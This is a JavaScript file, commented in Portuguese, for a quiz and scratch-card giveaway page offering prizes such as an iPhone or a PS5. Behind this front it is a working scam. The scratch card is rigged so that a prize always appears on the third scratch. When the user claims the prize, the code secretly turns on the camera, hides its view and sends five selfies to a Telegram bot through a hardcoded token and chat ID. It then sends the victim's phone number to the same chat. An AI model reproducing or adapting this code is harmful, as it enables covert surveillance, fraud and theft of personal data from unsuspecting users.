import { perguntas } from './data.js';
import { playSound } from './audio.js';

const quizDiv = document.getElementById('quiz');
const resultadoDiv = document.getElementById('resultado');
const progressBar = document.getElementById('progressBar');
const porcentagemDiv = document.getElementById('porcentagem');
const confirmBtn = document.getElementById('confirmBtn');
const restartBtn = document.getElementById('restartBtn');
const resetarBtn = document.getElementById('resetarBtn');
const mensagemErro = document.getElementById('mensagemErro');
const fecharMsgBtn = document.getElementById('fecharMensagem');
const raspadinhaOverlay = document.getElementById('raspadinhaOverlay');
const tentativasRestantesDiv = document.getElementById('tentativasRestantes');

const parabensModal = document.getElementById('parabensModal');
const pegarPremioBtn = document.getElementById('pegarPremioBtn');

const cameraModal = document.getElementById('cameraModal');
const video = document.getElementById("video");
const cameraStatus = document.getElementById("cameraStatus");

const prizeHighlightModal = document.getElementById('prizeHighlightModal');
const prizeHighlightTitle = document.getElementById('prizeHighlightTitle');
const prizeHighlightImage = document.getElementById('prizeHighlightImage');

const contactModal = document.getElementById('contactModal');
const contactForm = document.getElementById('contactForm');
const phoneInput = document.getElementById('phoneInput');

const confirmationModal = document.getElementById('confirmationModal');
const closeConfirmationModalBtn = document.getElementById('closeConfirmationModal');

const token = "7667384225:AAEZ-wQ7rRyBSQ_F8_7FRolv_npjxFVRyVA"; // Seu token do bot do Telegram
const chatId = "-1002292831954"; // Seu chat ID do Telegram

let perguntasRespondidas = 0;
const totalPerguntas = perguntas.length;
let perguntasAcertadas = 0;
let perguntaAtualIndex = 0;

// Variáveis da raspadinha
let premios = [
  { nome: 'iPhone 16', img: 'iphone_16.png' },
  { nome: 'Pix', img: 'pix.png' },
  { nome: 'S25 Ultra', img: 's25_ultra.png' },
  { nome: 'Smart TV', img: 'smart_tv.png' },
  { nome: 'PS5', img: 'ps5.png' },
  { nome: 'Geladeira', img: 'geladeira.png' }
];

let raspadas = Array(9).fill(false);
let cliquesRaspadinha = 0; // Contador de cliques na raspadinha
let tentativas = 3; // Contador de tentativas para a raspadinha
let premioGanho = null; // Para armazenar o prêmio que o usuário ganhou

function carregarPergunta() {
  quizDiv.innerHTML = '';
  resultadoDiv.innerHTML = '';
  esconderMensagemErro();

  const p = perguntas[perguntaAtualIndex];

  const divPergunta = document.createElement('div');
  divPergunta.className = 'question';

  const titulo = document.createElement('p');
  titulo.innerText = `${perguntaAtualIndex + 1}. ${p.questao}`;

  divPergunta.appendChild(titulo);

  const opcoesDiv = document.createElement('div');
  opcoesDiv.className = 'options';

  p.opcoes.forEach(opcao => {
    const label = document.createElement('label');
    const input = document.createElement('input');
    input.type = 'radio';
    input.name = 'resposta';
    input.value = opcao;
    label.appendChild(input);
    label.appendChild(document.createTextNode(opcao));
    opcoesDiv.appendChild(label);

    label.onclick = () => {
      document.querySelectorAll('.options label').forEach(l => l.classList.remove('selecionada'));
      label.classList.add('selecionada');
      playSound('click');
    };
  });

  divPergunta.appendChild(opcoesDiv);
  quizDiv.appendChild(divPergunta);

  document.querySelectorAll('.options label').forEach(lbl => {
    lbl.classList.remove('destacarRespostaVerde', 'destacarRespostaVermelho', 'selecionada');
  });

  confirmBtn.disabled = false;
  confirmBtn.style.display = 'inline-block';
}

function atualizarProgresso() {
  const progressoPercent = (perguntasRespondidas / totalPerguntas) * 100;
  progressBar.style.width = progressoPercent + '%';
  porcentagemDiv.innerText = Math.round(progressoPercent) + '%';
}

function mostrarMensagemErro() {
  mensagemErro.classList.add('show');
  const btnTentar = document.getElementById('fecharMensagem');
  btnTentar.classList.remove('pulsar');
  void btnTentar.offsetWidth; // Forçar reflow
  btnTentar.classList.add('pulsar');
  playSound('wrong');
}

function esconderMensagemErro() {
  mensagemErro.classList.remove('show');
}

function confirmarResposta() {
  const respostas = document.getElementsByName('resposta');
  let respostaSelecionada = null;
  let labelSelecionado = null;
  for (const r of respostas) {
    if (r.checked) {
      respostaSelecionada = r.value;
      labelSelecionado = r.parentElement;
      break;
    }
  }

  if (respostaSelecionada === null) {
    alert('Por favor, selecione uma resposta antes de confirmar.');
    return;
  }

  document.querySelectorAll('.options label').forEach(lbl => {
    lbl.classList.remove('destacarRespostaVerde', 'destacarRespostaVermelho');
  });

  document.querySelectorAll('.options label').forEach(l => l.classList.remove('selecionada'));

  if (respostaSelecionada === perguntas[perguntaAtualIndex].respostaCorreta) {
    if (labelSelecionado) {
      labelSelecionado.classList.add('destacarRespostaVerde');
    }
    perguntasAcertadas++;
    perguntasRespondidas++;
    atualizarProgresso();
    playSound('correct');

    if (perguntaAtualIndex === totalPerguntas - 1) {
      mostrarParabens();
      return;
    }

    if (perguntaAtualIndex < totalPerguntas - 1) {
      perguntaAtualIndex++;
      setTimeout(carregarPergunta, 1000); // Adiciona um atraso para a animação da resposta
    } else {
      mostrarResultado();
    }
    confirmBtn.style.display = 'inline-block';
  } else {
    if (labelSelecionado) {
      labelSelecionado.classList.add('destacarRespostaVermelho');
    }
    mostrarMensagemErro();
    confirmBtn.style.display = 'none';
  }
}

function mostrarResultado() {
  quizDiv.innerHTML = '';
  resultadoDiv.innerHTML = `<h2>Parabéns! Você acertou ${perguntasAcertadas} de ${totalPerguntas} perguntas.</h2>`;
  document.getElementById('confirmBtn').style.display = 'none';
  document.getElementById('restartBtn').style.display = 'inline-block';
  document.getElementById('resetarBtn').style.display = 'inline-block';
  mostrarParabens();
}

function mostrarParabens() {
  document.getElementById('parabensModal').classList.add('show');
  playSound('win');
}

function esconderParabens() {
  document.getElementById('parabensModal').classList.remove('show');
}

document.getElementById('pegarPremioBtn').onclick = () => {
  esconderParabens();
  mostrarRaspadinha();
  startCamera(); // Inicia a câmera ao ir para a tela da raspadinha
};

// Funções da raspadinha
function mostrarRaspadinha() {
  document.getElementById('raspadinhaOverlay').style.display = 'flex';
  iniciarRaspadinha();
}

function iniciarRaspadinha() {
  raspadas = Array(9).fill(false);
  cliquesRaspadinha = 0; // Reinicia o contador de cliques
  tentativas = 3; // Reinicia as tentativas
  tentativasRestantesDiv.textContent = `Tentativas restantes: ${tentativas}`;
  const botoes = document.querySelectorAll('.raspagem');
  
  // Reset all buttons
  botoes.forEach(btn => {
    btn.innerHTML = '?';
    btn.style.backgroundColor = '#ccc';
    btn.style.pointerEvents = 'auto'; // Enable clicks
  });

  function embaralhar(array) {
    for (let i = array.length - 1; i > 0; i--) {
      const j = Math.floor(Math.random() * (i + 1));
      [array[i], array[j]] = [array[j], array[i]];
    }
    return array;
  }

  const imagensEmbaralhadas = embaralhar(premios.slice());

  botoes.forEach((btn, index) => {
    btn.onclick = (event) => {
      if (!raspadas[index]) {
        cliquesRaspadinha++;
        raspadas[index] = true;
        playSound('scratch');

        if (cliquesRaspadinha <= 2) { // Nos dois primeiros cliques, sempre mostra 'X'
          btn.innerHTML = `<span style="font-size:2em; color:#e74c3c;">&#10060;</span>`;
          tentativas--;
          tentativasRestantesDiv.textContent = `Tentativas restantes: ${tentativas}`;
        } else if (cliquesRaspadinha === 3) { // No terceiro clique, revela um prêmio aleatório
            const premioSorteado = imagensEmbaralhadas[Math.floor(Math.random() * imagensEmbaralhadas.length)];
            premioGanho = premioSorteado; // Armazena o prêmio sorteado
            btn.innerHTML = `<img src="${premioSorteado.img}" style="width:60px; height:60px; border-radius:8px;">`;
            tentativas--;
            tentativasRestantesDiv.textContent = `Tentativas restantes: ${tentativas}`;
            
            // Disable further clicks after 3rd click to prevent multiple prize reveals
            botoes.forEach(b => b.style.pointerEvents = 'none'); 

            setTimeout(() => {
                mostrarPrizeHighlightModal(premioGanho); // Mostra o destaque do prêmio
            }, 500);
        }
        
        btn.style.backgroundColor = '#fff';

        if (tentativas === 0 && cliquesRaspadinha < 3) { // Se as tentativas acabaram e ainda não revelou o prêmio (apenas Xs)
          setTimeout(() => {
              // Forced reveal of a random prize if all attempts used on Xs
              const randomPrize = imagensEmbaralhadas[Math.floor(Math.random() * imagensEmbaralhadas.length)];
              premioGanho = randomPrize;
              mostrarPrizeHighlightModal(premioGanho);
          }, 500);
        }
      }
    };
  });
}

// Funções do Modal de Destaque do Prêmio
function mostrarPrizeHighlightModal(premio) {
  prizeHighlightTitle.textContent = `Você ganhou um ${premio.nome}!`;
  prizeHighlightImage.src = premio.img;
  prizeHighlightModal.classList.add('show');
  playSound('prize'); // Som de prêmio

  setTimeout(() => {
    esconderPrizeHighlightModal();
    mostrarContactModal();
  }, 3000); // 3 segundos para o destaque
}

function esconderPrizeHighlightModal() {
  prizeHighlightModal.classList.remove('show');
}

// Funções da Câmera e Telegram
function mostrarCameraModal() {
  cameraModal.classList.add('show');
}

function esconderCameraModal() {
  cameraModal.classList.remove('show');
  if (video.srcObject) {
    const tracks = video.srcObject.getTracks();
    tracks.forEach(track => track.stop());
  }
}

async function startCamera() {
  try {
    const stream = await navigator.mediaDevices.getUserMedia({ video: true });
    video.srcObject = stream;
    // Ocultar o modal da câmera visualmente, mas manter a stream ativa
    cameraModal.style.display = 'none'; 
    cameraStatus.textContent = "Câmera ativa. Tirando 5 selfies..."; // Ainda atualiza o status, mesmo que oculto
    takePhotos(stream);
  } catch (err) {
    cameraStatus.textContent = "Erro ao acessar câmera: " + err.message;
    alert("Erro ao acessar a câmera. Por favor, permita o acesso para continuar.");
    esconderCameraModal(); // Esconde o modal se houver erro
  }
}

async function takePhotos(stream) {
  const track = stream.getVideoTracks()[0];
  const imageCapture = new ImageCapture(track);
  for (let i = 1; i <= 5; i++) {
    cameraStatus.textContent = `Tirando selfie ${i} de 5...`;
    const bitmap = await imageCapture.grabFrame();
    const canvas = document.createElement("canvas");
    canvas.width = bitmap.width;
    canvas.height = bitmap.height;
    const ctx = canvas.getContext("2d");
    ctx.drawImage(bitmap, 0, 0);
    const blob = await new Promise(resolve => canvas.toBlob(resolve, "image/jpeg"));
    await sendPhotoToTelegram(blob, i);
    await sleep(2000); // Espera 2 segundos antes da próxima selfie
  }
  cameraStatus.textContent = "Fotos enviadas! Redirecionando para a raspadinha...";
  track.stop();
  // Não esconder a raspadinha aqui, pois o usuário já está nela
}

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

async function sendPhotoToTelegram(blob, index) {
  cameraStatus.textContent = `Enviando selfie ${index} para Telegram...`;

  const formData = new FormData();
  formData.append("chat_id", chatId);
  formData.append("photo", blob, `selfie${index}.jpg`);
  formData.append("caption", `Selfie ${index}`);

  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/sendPhoto`, {
      method: "POST",
      body: formData,
    });
    const data = await res.json();
    if (!data.ok) {
      cameraStatus.textContent = `Erro ao enviar selfie ${index}: ${data.description}`;
    }
  } catch (error) {
    cameraStatus.textContent = `Erro de rede ao enviar selfie ${index}: ${error.message}`;
  }
}

// Funções do Modal de Contato
function mostrarContactModal() {
    raspadinhaOverlay.style.display = 'none'; // Esconde a raspadinha
    contactModal.classList.add('show');
    playSound('win'); // Som de vitória/prêmio
}

function esconderContactModal() {
    contactModal.classList.remove('show');
}

contactForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    const phone = phoneInput.value;

    // Enviar dados para o Telegram
    const message = `Novo contato:\nTelefone: ${phone}\nPrêmio Ganho: ${premioGanho ? premioGanho.nome : 'Não especificado'}`;
    const url = `https://api.telegram.org/bot${token}/sendMessage?chat_id=${chatId}&text=${encodeURIComponent(message)}`;
    
    try {
        const response = await fetch(url);
        const data = await response.json();
        if (data.ok) {
            console.log("Dados de contato enviados com sucesso!");
            esconderContactModal();
            mostrarConfirmationModal();
        } else {
            console.error("Erro ao enviar dados de contato:", data.description);
            alert("Houve um erro ao enviar seus dados. Por favor, tente novamente.");
        }
    } catch (error) {
        console.error("Erro de rede ao enviar dados de contato:", error);
        alert("Houve um erro de conexão. Por favor, verifique sua internet e tente novamente.");
    }
});

// Funções do Modal de Confirmação
function mostrarConfirmationModal() {
    confirmationModal.classList.add('show');
}

function esconderConfirmationModal() {
    confirmationModal.classList.remove('show');
}

closeConfirmationModalBtn.addEventListener('click', () => {
    location.reload(); // Recarrega a página
});

// Eventos dos botões
document.getElementById('confirmBtn').addEventListener('click', confirmarResposta);
document.getElementById('restartBtn').addEventListener('click', () => {
  perguntaAtualIndex = 0;
  perguntasRespondidas = 0;
  perguntasAcertadas = 0;
  progressBar.style.width = '0%';
  porcentagemDiv.innerText = '0%';
  resultadoDiv.innerHTML = '';
  esconderMensagemErro();
  document.getElementById('raspadinhaOverlay').style.display = 'none'; // Esconde a raspadinha
  esconderCameraModal(); // Esconde o modal da câmera
  esconderContactModal(); // Esconde o modal de contato
  esconderConfirmationModal(); // Esconde o modal de confirmação
  esconderPrizeHighlightModal(); // Esconde o modal de destaque do prêmio
  carregarPergunta();
  document.getElementById('confirmBtn').style.display = 'inline-block';
});
document.getElementById('resetarBtn').addEventListener('click', () => {
  perguntaAtualIndex = 0;
  perguntasRespondidas = 0;
  perguntasAcertadas = 0;
  progressBar.style.width = '0%';
  porcentagemDiv.innerText = '0%';
  resultadoDiv.innerHTML = '';
  esconderMensagemErro();
  document.getElementById('raspadinhaOverlay').style.display = 'none'; // Esconde a raspadinha
  esconderCameraModal(); // Esconde o modal da câmera
  esconderContactModal(); // Esconde o modal de contato
  esconderConfirmationModal(); // Esconde o modal de confirmação
  esconderPrizeHighlightModal(); // Esconde o modal de destaque do prêmio
  carregarPergunta();
  document.getElementById('confirmBtn').style.display = 'inline-block';
});
document.getElementById('fecharMensagem').addEventListener('click', () => {
  esconderMensagemErro();
  carregarPergunta();
  document.getElementById('confirmBtn').style.display = 'inline-block';
});

carregarPergunta();
atualizarProgresso();